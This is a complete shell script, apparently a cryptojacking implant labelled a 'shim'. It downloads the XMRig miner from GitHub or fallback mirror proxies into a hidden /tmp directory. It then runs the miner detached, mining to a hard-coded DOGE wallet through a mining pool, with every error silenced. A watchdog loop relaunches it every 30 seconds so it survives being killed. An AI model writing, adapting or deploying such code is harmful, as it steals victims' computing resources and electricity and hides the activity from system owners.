#!/bin/sh
# k292 shim v2 - cpu miner (xmrig static) + watchdog ; arg1 = worker name
WK="${1:-k292-x}"
W="DOGE:DQ6YdCUJg5T4vqXae7PJMbNipNbAgCEydb.$WK"
D=/tmp/.k292
mkdir -p "$D" 2>/dev/null || { D=/var/tmp/.k292; mkdir -p "$D" 2>/dev/null; }
BIN="$D/xm"
if [ ! -x "$BIN" ] || [ ! -s "$BIN" ]; then
  if mkdir "$D/.lk" 2>/dev/null; then
    U="https://github.com/xmrig/xmrig/releases/download/v6.22.2/xmrig-6.22.2-linux-static-x64.tar.gz"
    for u in "$U" "https://ghproxy.net/$U" "https://ghfast.top/$U" "https://gh-proxy.com/$U" "https://mirror.ghproxy.com/$U"; do
      (curl -fsSL -m 150 -o "$D/x.tgz.$$" "$u" 2>/dev/null || wget -q -T 150 -O "$D/x.tgz.$$" "$u" 2>/dev/null)
      if [ -s "$D/x.tgz.$$" ]; then
        mkdir -p "$D/x.$$"; tar xzf "$D/x.tgz.$$" -C "$D/x.$$" 2>/dev/null
        for f in "$D"/x.$$/xmrig-*/xmrig; do [ -f "$f" ] && cp "$f" "$BIN" 2>/dev/null && break; done
        rm -rf "$D/x.$$" "$D/x.tgz.$$"
        if [ -s "$BIN" ]; then chmod +x "$BIN" 2>/dev/null; break; fi
      fi
    done
    rmdir "$D/.lk" 2>/dev/null
  fi
fi
[ -x "$BIN" ] || exit 0
ARGS="-o rx.unmineable.com:3333 -u $W -p x -k -t 1 --randomx-mode=light --donate-level=1 --print-time=120 --log-file=$D/m.log"
pgrep -f "$BIN" >/dev/null 2>&1 || setsid "$BIN" $ARGS >/dev/null 2>&1 &
if [ ! -f "$D/wd.pid" ] || ! kill -0 "$(cat "$D/wd.pid" 2>/dev/null)" 2>/dev/null; then
  ( while true; do pgrep -f "$BIN" >/dev/null 2>&1 || setsid "$BIN" $ARGS >/dev/null 2>&1 & sleep 30; done >/dev/null 2>&1 & echo $! > "$D/wd.pid" )
fi
exit 0
